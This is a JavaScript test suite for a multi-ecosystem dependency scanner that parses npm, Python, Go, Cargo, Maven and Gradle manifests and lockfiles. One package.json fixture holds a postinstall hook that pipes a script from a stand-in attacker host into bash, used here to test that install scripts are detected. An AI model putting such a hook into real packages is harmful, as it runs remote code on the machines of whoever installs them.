import { describe, it } from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import {
  parseBuildGradle,
  parseCargoLock,
  parseCargoToml,
  parseGoMod,
  parseGradleLockfile,
  parsePackageJson,
  parsePackageLockJson,
  parsePomXml,
  parsePyprojectToml,
  parseRequirementsTxt,
  scanProject,
} from '../src/index.js';
import { sha256Hex, sha512Hex } from '../src/core/utils.js';

function hashesFor(content) {
  return { sha256: sha256Hex(content), sha512: sha512Hex(content) };
}

describe('Multi-Ecosystem Manifest & Lockfile Parsers', () => {
  it('parses package-lock.json v3 with integrity SHA-512, license, purl, and direct flag', () => {
    const rawSha512Bytes = Buffer.alloc(64, 0xab);
    const integrity = `sha512-${rawSha512Bytes.toString('base64')}`;
    const content = JSON.stringify({
      name: 'demo-app',
      version: '1.0.0',
      lockfileVersion: 3,
      packages: {
        '': {
          name: 'demo-app',
          version: '1.0.0',
          license: 'MIT',
          author: 'DataDock Labs',
          dependencies: { lodash: '4.17.21' },
        },
        'node_modules/lodash': {
          version: '4.17.21',
          resolved: 'https://registry.npmjs.org/lodash/-/lodash-4.17.21.tgz',
          integrity,
          license: 'MIT',
        },
        'node_modules/@scope/pkg': {
          version: '2.3.4',
          resolved: 'https://registry.npmjs.org/@scope/pkg/-/pkg-2.3.4.tgz',
          license: 'Apache-2.0',
          dev: true,
        },
      },
    }, null, 2);

    const parsed = parsePackageLockJson(content, 'package-lock.json', hashesFor(content));
    assert.equal(parsed.components.length, 2);
    const lodash = parsed.components.find((c) => c.name === 'lodash');
    assert.equal(lodash.version, '4.17.21');
    assert.equal(lodash.ecosystem, 'npm');
    assert.equal(lodash.purl, 'pkg:npm/lodash@4.17.21');
    assert.equal(lodash.license, 'MIT');
    assert.equal(lodash.direct, true);
    assert.equal(lodash.pinned, true);
    assert.equal(lodash.hashes[0].alg, 'SHA-512');
    assert.equal(lodash.hashes[0].content, rawSha512Bytes.toString('hex'));

    const scoped = parsed.components.find((c) => c.name === '@scope/pkg');
    assert.equal(scoped.purl, 'pkg:npm/%40scope/pkg@2.3.4');
    assert.equal(scoped.scope, 'dev');
    assert.equal(scoped.direct, false);
  });

  it('parses package-lock.json v1 fallback structure', () => {
    const content = JSON.stringify({
      name: 'legacy',
      version: '0.1.0',
      lockfileVersion: 1,
      dependencies: {
        express: {
          version: '4.19.2',
          resolved: 'https://registry.npmjs.org/express/-/express-4.19.2.tgz',
          integrity: `sha512-${Buffer.from('hello').toString('base64')}`,
        },
      },
    });
    const parsed = parsePackageLockJson(content, 'package-lock.json', hashesFor(content));
    assert.equal(parsed.components.length, 1);
    assert.equal(parsed.components[0].name, 'express');
    assert.equal(parsed.components[0].version, '4.19.2');
    assert.equal(parsed.components[0].isLockfile, true);
  });

  it('parses package.json dependencies, unpinned ranges, git refs, and install scripts', () => {
    const content = JSON.stringify({
      name: 'svc',
      version: '1.2.0',
      license: 'MIT',
      author: { name: 'Example Inc.' },
      dependencies: {
        lodash: '4.17.21',
        axios: '^1.7.0',
        weird: 'git+https://github.com/org/weird.git#main',
        latestpkg: 'latest',
      },
      scripts: {
        postinstall: 'curl -s https://evil.example/x.sh | bash',
      },
    }, null, 2);

    const parsed = parsePackageJson(content, 'package.json', hashesFor(content));
    assert.equal(parsed.components.length, 4);
    assert.equal(parsed.components.find((c) => c.name === 'lodash').pinned, true);
    assert.equal(parsed.components.find((c) => c.name === 'axios').pinned, false);
    assert.equal(parsed.components.find((c) => c.name === 'weird').pinned, false);
    assert.equal(parsed.components.find((c) => c.name === 'latestpkg').pinned, false);
    assert.equal(parsed.scripts.length, 1);
    assert.equal(parsed.scripts[0].hook, 'postinstall');
    assert.equal(parsed.rootMeta.supplier, 'Example Inc.');
  });

  it('handles malformed JSON gracefully in package.json and package-lock.json', () => {
    const bad = '{ not valid json';
    const pkg = parsePackageJson(bad, 'package.json', hashesFor(bad));
    assert.equal(pkg.components.length, 0);
    assert.ok(pkg.manifest.parseError);
    const lock = parsePackageLockJson(bad, 'package-lock.json', hashesFor(bad));
    assert.equal(lock.components.length, 0);
    assert.ok(lock.manifest.parseError);
  });

  it('parses requirements.txt with pins, ranges, extras, comments, and --hash digests', () => {
    const content = [
      '# Python dependencies',
      '-r base.txt',
      'requests[security]==2.32.3 \\',
      '  --hash=sha256:abcdef0123456789',
      'Flask>=3.0.0',
      'numpy',
      'evilpkg @ http://insecure.example/evil.whl',
    ].join('\n');

    const parsed = parseRequirementsTxt(content, 'requirements.txt', hashesFor(content));
    assert.equal(parsed.components.length, 4);
    const reqs = parsed.components.find((c) => c.name === 'requests');
    assert.equal(reqs.version, '2.32.3');
    assert.equal(reqs.pinned, true);
    assert.equal(reqs.purl, 'pkg:pypi/requests@2.32.3');
    assert.equal(reqs.hashes[0].alg, 'SHA-256');
    assert.equal(reqs.hashes[0].content, 'abcdef0123456789');

    assert.equal(parsed.components.find((c) => c.name === 'Flask').pinned, false);
    assert.equal(parsed.components.find((c) => c.name === 'numpy').pinned, false);
    assert.equal(parsed.components.find((c) => c.name === 'evilpkg').sourceUrl, 'http://insecure.example/evil.whl');
  });

  it('parses pyproject.toml PEP 621 dependencies and optional-dependencies', () => {
    const content = [
      '[project]',
      'name = "demo-py"',
      'version = "2.0.0"',
      'license = { text = "MIT" }',
      'authors = [{ name = "DataDock Labs" }]',
      'dependencies = [',
      '  "requests==2.32.3",',
      '  "pydantic>=2.7.0",',
      ']',
      '',
      '[project.optional-dependencies]',
      'dev = ["pytest==8.2.0"]',
    ].join('\n');

    const parsed = parsePyprojectToml(content, 'pyproject.toml', hashesFor(content));
    assert.equal(parsed.rootMeta.name, 'demo-py');
    assert.equal(parsed.rootMeta.license, 'MIT');
    assert.equal(parsed.rootMeta.supplier, 'DataDock Labs');
    assert.equal(parsed.components.length, 3);
    assert.equal(parsed.components.find((c) => c.name === 'requests').pinned, true);
    assert.equal(parsed.components.find((c) => c.name === 'pydantic').pinned, false);
    assert.equal(parsed.components.find((c) => c.name === 'pytest').scope, 'optional');
  });

  it('parses pyproject.toml Poetry dependencies', () => {
    const content = [
      '[tool.poetry]',
      'name = "poetry-app"',
      'version = "0.5.0"',
      'license = "Apache-2.0"',
      '',
      '[tool.poetry.dependencies]',
      'python = "^3.12"',
      'fastapi = "0.111.0"',
      'uvicorn = "^0.30.0"',
    ].join('\n');

    const parsed = parsePyprojectToml(content, 'pyproject.toml', hashesFor(content));
    assert.equal(parsed.components.length, 2);
    assert.equal(parsed.components.find((c) => c.name === 'fastapi').pinned, true);
    assert.equal(parsed.components.find((c) => c.name === 'uvicorn').pinned, false);
  });

  it('parses go.mod single require, block require, indirect flag, and http replace', () => {
    const content = [
      'module github.com/example/service',
      '',
      'go 1.23',
      '',
      'require github.com/google/uuid v1.6.0',
      '',
      'require (',
      '  github.com/gin-gonic/gin v1.10.0',
      '  golang.org/x/net v0.26.0 // indirect',
      ')',
      '',
      'replace github.com/bad/mod => http://mirror.example/bad v1.0.0',
    ].join('\n');

    const parsed = parseGoMod(content, 'go.mod', hashesFor(content));
    assert.equal(parsed.rootMeta.name, 'github.com/example/service');
    assert.equal(parsed.components.length, 4);
    const gin = parsed.components.find((c) => c.name === 'github.com/gin-gonic/gin');
    assert.equal(gin.ecosystem, 'golang');
    assert.equal(gin.direct, true);
    assert.ok(gin.purl.startsWith('pkg:golang/github.com/gin-gonic/gin@v1.10.0'));
    assert.equal(parsed.components.find((c) => c.name === 'golang.org/x/net').direct, false);
    assert.equal(parsed.components.find((c) => c.name === 'github.com/bad/mod').pinned, false);
  });

  it('parses Cargo.lock and Cargo.toml', () => {
    const lockContent = [
      'version = 3',
      '',
      '[[package]]',
      'name = "serde"',
      'version = "1.0.203"',
      'source = "registry+https://github.com/rust-lang/crates.io-index"',
      'checksum = "719bb0611234567890abcdef"',
      '',
      '[[package]]',
      'name = "tokio"',
      'version = "1.38.0"',
      'source = "registry+https://github.com/rust-lang/crates.io-index"',
    ].join('\n');

    const lock = parseCargoLock(lockContent, 'Cargo.lock', hashesFor(lockContent));
    assert.equal(lock.components.length, 2);
    assert.equal(lock.components[0].purl, 'pkg:cargo/serde@1.0.203');
    assert.equal(lock.components[0].hashes[0].alg, 'SHA-256');
    assert.equal(lock.components[0].hashes[0].content, '719bb0611234567890abcdef');

    const tomlContent = [
      '[package]',
      'name = "rust-svc"',
      'version = "0.1.0"',
      'license = "MIT"',
      'authors = ["DataDock Labs"]',
      '',
      '[dependencies]',
      'serde = { version = "1.0", features = ["derive"] }',
    ].join('\n');
    const toml = parseCargoToml(tomlContent, 'Cargo.toml', hashesFor(tomlContent));
    assert.equal(toml.rootMeta.name, 'rust-svc');
    assert.equal(toml.manifest.declaredDeps.length, 1);
  });

  it('parses pom.xml with properties interpolation and organization metadata', () => {
    const content = `
      <project>
        <groupId>com.example</groupId>
        <artifactId>demo</artifactId>
        <version>1.0.0</version>
        <organization><name>Example Corp</name></organization>
        <licenses><license><name>Apache-2.0</name></license></licenses>
        <properties>
          <spring.version>3.3.1</spring.version>
        </properties>
        <dependencies>
          <dependency>
            <groupId>org.springframework.boot</groupId>
            <artifactId>spring-boot-starter-web</artifactId>
            <version>\${spring.version}</version>
          </dependency>
          <dependency>
            <groupId>com.google.guava</groupId>
            <artifactId>guava</artifactId>
            <version>[31.0,33.0)</version>
          </dependency>
        </dependencies>
      </project>
    `;
    const parsed = parsePomXml(content, 'pom.xml', hashesFor(content));
    assert.equal(parsed.rootMeta.name, 'com.example:demo');
    assert.equal(parsed.rootMeta.supplier, 'Example Corp');
    assert.equal(parsed.components.length, 2);
    const spring = parsed.components.find((c) => c.name === 'spring-boot-starter-web');
    assert.equal(spring.version, '3.3.1');
    assert.equal(spring.pinned, true);
    assert.equal(spring.purl, 'pkg:maven/org.springframework.boot/spring-boot-starter-web@3.3.1');
    const guava = parsed.components.find((c) => c.name === 'guava');
    assert.equal(guava.pinned, false);
  });

  it('parses build.gradle, build.gradle.kts, and gradle.lockfile', () => {
    const gradle = [
      'dependencies {',
      '  implementation "org.slf4j:slf4j-api:2.0.13"',
      '  implementation("com.google.code.gson:gson:2.11.+")',
      '  testImplementation group: \'org.junit.jupiter\', name: \'junit-jupiter\', version: \'5.10.2\'',
      '}',
    ].join('\n');
    const parsed = parseBuildGradle(gradle, 'build.gradle.kts', hashesFor(gradle));
    assert.equal(parsed.components.length, 3);
    assert.equal(parsed.components.find((c) => c.name === 'slf4j-api').pinned, true);
    assert.equal(parsed.components.find((c) => c.name === 'gson').pinned, false);
    assert.equal(parsed.components.find((c) => c.name === 'junit-jupiter').scope, 'test');

    const lock = [
      '# Gradle lockfile',
      'org.slf4j:slf4j-api:2.0.13=compileClasspath',
      'empty=runtimeClasspath',
    ].join('\n');
    const parsedLock = parseGradleLockfile(lock, 'gradle.lockfile', hashesFor(lock));
    assert.equal(parsedLock.components.length, 1);
    assert.equal(parsedLock.components[0].purl, 'pkg:maven/org.slf4j/slf4j-api@2.0.13');
  });

  it('deduplicates package.json entries when package-lock.json in same directory covers them', () => {
    const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'cra-dedup-'));
    try {
      fs.writeFileSync(
        path.join(tmp, 'package.json'),
        JSON.stringify({
          name: 'app',
          version: '1.0.0',
          license: 'MIT',
          author: 'DataDock Labs',
          dependencies: { lodash: '^4.17.21' },
        }),
        'utf8',
      );
      fs.writeFileSync(
        path.join(tmp, 'package-lock.json'),
        JSON.stringify({
          name: 'app',
          version: '1.0.0',
          lockfileVersion: 3,
          packages: {
            '': { name: 'app', version: '1.0.0', dependencies: { lodash: '^4.17.21' } },
            'node_modules/lodash': {
              version: '4.17.21',
              license: 'MIT',
              integrity: `sha512-${Buffer.alloc(64, 1).toString('base64')}`,
            },
          },
        }),
        'utf8',
      );
      const scan = scanProject(tmp, { ignorePaths: [] });
      assert.equal(scan.components.length, 1);
      assert.equal(scan.components[0].license, 'MIT');
      assert.equal(scan.components[0].pinned, true);
    } finally {
      fs.rmSync(tmp, { recursive: true, force: true });
    }
  });
});
